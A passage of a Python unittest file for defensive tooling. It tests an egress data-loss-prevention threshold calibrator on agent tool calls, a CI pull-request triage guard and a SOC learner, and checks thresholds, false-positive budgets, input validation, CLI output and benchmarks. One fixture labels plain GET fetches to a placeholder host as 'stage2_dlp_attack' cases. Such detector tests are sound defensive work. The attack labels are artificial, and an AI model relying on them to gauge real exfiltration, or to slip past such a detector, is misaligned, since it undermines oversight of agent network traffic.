                f"m{i}", web_task, ToolCall("http_fetch", {"url": f"http://plain.example.org/p{i}", "method": "GET"}), True, "stage2_dlp_attack"
            )
            for i in range(5)
        ]
        fb_out = egress_dlp_threshold_calibrator.run_use_case(
            corpus=unsat_corpus,
            thresholds=(0.30, 0.45),
            max_false_positive_rate=0.10,
        )
        self.assertFalse(fb_out["metrics"]["fpr_budget_met"])
        self.assertAlmostEqual(fb_out["metrics"]["recommended_threshold"], 0.45, places=4)
        self.assertAlmostEqual(fb_out["metrics"]["best_fpr"], 0.3333, places=4)

        # 3. Sub-micro thresholds strictly in (0.0, 1.0) must never collapse to 0.0 or 1.0
        for edge_thr in (1e-7, 1.0 - 1e-7):
            with self.subTest(edge_thr=edge_thr):
                edge_out = egress_dlp_threshold_calibrator.run_use_case(
                    thresholds=(edge_thr,),
                    max_false_positive_rate=1.0,
                    seed=42,
                )
                rec = edge_out["metrics"]["recommended_threshold"]
                self.assertGreater(rec, 0.0)
                self.assertLess(rec, 1.0)

    def test_scaled_corpus_has_no_nested_aliasing(self) -> None:
        corpus_2x = egress_dlp_threshold_calibrator.build_default_dlp_corpus(seed=42, scale=2)
        c1 = next(item for item in corpus_2x if item.case_id == "atk-s2-02")
        c2 = next(item for item in corpus_2x if item.case_id == "atk-s2-02-s2")
        self.assertIsNot(c1.call.arguments["headers"], c2.call.arguments["headers"])
        self.assertNotEqual(c1.call.arguments["url"], c2.call.arguments["url"])

    def test_determinism_and_defensive_copying(self) -> None:
        first = egress_dlp_threshold_calibrator.run_use_case(seed=17)
        snap = copy.deepcopy(first)
        first["metrics"]["best_f1"] = 0.0
        first["result"]["threshold_sweep"].clear()
        second = egress_dlp_threshold_calibrator.run_use_case(seed=17)
        self.assertEqual(second, snap)

    def test_invalid_inputs_raise_value_error(self) -> None:
        corpus = egress_dlp_threshold_calibrator.build_default_dlp_corpus(seed=42)
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(corpus=[])
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(thresholds=[])
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(thresholds=[0.0, 0.5])
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(thresholds=[0.5, 1.0])
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(thresholds=[float("nan")])
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(max_false_positive_rate=-0.1)
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(max_false_positive_rate=1.2)
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(scale=0)
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(corpus=[corpus[0], corpus[0]])
        benign_only = [c for c in corpus if not c.is_malicious]
        with self.assertRaises(ValueError):
            egress_dlp_threshold_calibrator.run_use_case(corpus=benign_only)


class TestUseCasesCLIAndBenchmarks(unittest.TestCase):
    """Verify `use_cases` CLI, `benchmarks.bench_use_cases`, ASCII safety, and metadata integrity."""

    def test_list_and_run_all_use_cases(self) -> None:
        meta = list_use_cases()
        self.assertEqual(len(meta), 3)
        slugs = [m["slug"] for m in meta]
        self.assertEqual(
            slugs,
            [
                "ci_pr_triage_guard",
                "multi_tenant_soc_learner",
                "egress_dlp_threshold_calibrator",
            ],
        )
        payload = run_all_use_cases(seed=42)
        self.assertEqual([u["slug"] for u in payload["use_cases"]], slugs)

    def test_use_cases_cli_json_and_only_filter(self) -> None:
        buf = io.StringIO()
        with mock.patch("sys.stdout", buf):
            rc = use_cases_main(["--seed", "42", "--json"])
        self.assertEqual(rc, 0)
        parsed = json.loads(buf.getvalue())
        self.assertEqual(len(parsed["use_cases"]), 3)

        buf_only = io.StringIO()
        with mock.patch("sys.stdout", buf_only):
            rc_only = use_cases_main(["--only", "ci_pr_triage_guard", "--json"])
        self.assertEqual(rc_only, 0)
        parsed_only = json.loads(buf_only.getvalue())
        self.assertEqual(len(parsed_only["use_cases"]), 1)
        self.assertEqual(parsed_only["use_cases"][0]["slug"], "ci_pr_triage_guard")

        buf_human = io.StringIO()
        with mock.patch("sys.stdout", buf_human):
            rc_human = use_cases_main(["--only", "ci_pr_triage_guard"])
        self.assertEqual(rc_human, 0)
        self.assertIn("ci_pr_triage_guard", buf_human.getvalue())

    def test_human_clis_are_ascii_safe_under_cp437(self) -> None:
        repo_root = Path(__file__).resolve().parent.parent
        env = dict(os.environ)
        env["PYTHONUTF8"] = "0"
        env["PYTHONIOENCODING"] = "cp437"
        env["PYTHONDONTWRITEBYTECODE"] = "1"
        for cmd in (
            [sys.executable, "-B", "-m", "use_cases", "--only", "ci_pr_triage_guard"],
            [sys.executable, "-B", "-m", "benchmarks.bench_use_cases", "--runs", "1", "--warmup", "0"],
        ):
            with self.subTest(cmd=cmd):
                proc = subprocess.run(
                    cmd,
                    cwd=str(repo_root),
                    env=env,
                    capture_output=True,
                    text=True,
                    encoding="cp437",
                    check=False,
                )
                self.assertEqual(proc.returncode, 0, msg=proc.stderr)
                self.assertTrue(proc.stdout.isascii())

    def test_benchmarks_schema_timings_ablation_and_cli(self) -> None:
        report = run_benchmarks(runs=3, seed=42, warmup=1)
        self.assertEqual(report["runs"], 3)
        self.assertEqual(report["seed"], 42)
        entries = report["benchmarks"]
        self.assertEqual(len(entries), 3)

        by_slug = {e["slug"]: e for e in entries}
        expected_slugs = {
            "ci_pr_triage_guard",
            "multi_tenant_soc_learner",
            "egress_dlp_threshold_calibrator",
        }
        self.assertEqual(set(by_slug.keys()), expected_slugs)

        for slug, entry in by_slug.items():
            with self.subTest(slug=slug):
                for field in ("mean_ms", "p50_ms", "p95_ms", "ops_per_sec", "peak_memory_kb"):
                    val = entry[field]
                    self.assertIsInstance(val, (int, float))
                    self.assertTrue(math.isfinite(val))
                    self.assertGreater(val, 0.0)
                self.assertGreaterEqual(entry["p95_ms"], entry["p50_ms"])
                self.assertIsInstance(entry["quality_metrics"], dict)
                self.assertGreater(len(entry["quality_metrics"]), 0)
                self.assertIsInstance(entry["baseline_comparison"], dict)

        # Verify scaling fields and controlled fast-path ablation invariants
        uc1_cmp = by_slug["ci_pr_triage_guard"]["baseline_comparison"]
        self.assertLessEqual(uc1_cmp["scale_3x_runs"], 3)
        self.assertGreater(uc1_cmp["scale_3x_p50_ms"], 0.0)

        uc2_cmp = by_slug["multi_tenant_soc_learner"]["baseline_comparison"]
        self.assertLessEqual(uc2_cmp["half_horizon_runs"], 3)
        self.assertGreater(uc2_cmp["half_horizon_p50_ms"], 0.0)

        uc3_cmp = by_slug["egress_dlp_threshold_calibrator"]["baseline_comparison"]
        self.assertTrue(uc3_cmp["decisions_identical"])
        self.assertGreaterEqual(uc3_cmp["stage2_invocation_reduction_pct"], 35.0)
        self.assertAlmostEqual(uc3_cmp["risk_threshold"], 0.45, places=4)

        # Verify --runs 1 strictly caps secondary scaling runs to 1
        single_report = run_benchmarks(runs=1, seed=42, warmup=0)
        single_by_slug = {e["slug"]: e for e in single_report["benchmarks"]}
        self.assertEqual(single_by_slug["ci_pr_triage_guard"]["baseline_comparison"]["scale_3x_runs"], 1)
        self.assertEqual(single_by_slug["multi_tenant_soc_learner"]["baseline_comparison"]["half_horizon_runs"], 1)

        # CLI subprocess check for --json exit code 0
        repo_root = Path(__file__).resolve().parent.parent
        proc = subprocess.run(
            [sys.executable, "-B", "-m", "benchmarks.bench_use_cases", "--runs", "3", "--warmup", "1", "--json"],
            cwd=str(repo_root),
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, msg=proc.stderr)
        cli_json = json.loads(proc.stdout)
        self.assertEqual(len(cli_json["benchmarks"]), 3)

        # Invalid benchmark args raise ValueError
        with self.assertRaises(ValueError):
            run_benchmarks(runs=0)
        with self.assertRaises(ValueError):
            run_benchmarks(warmup=-1)

        # In-process bench_main human table output check
        buf = io.StringIO()
        with mock.patch("sys.stdout", buf):
            rc = bench_main(["--runs", "2", "--warmup", "0", "--seed", "42"])
        self.assertEqual(rc, 0)
        self.assertIn("ci_pr_triage_guard", buf.getvalue())


if __name__ == "__main__":
    unittest.main()
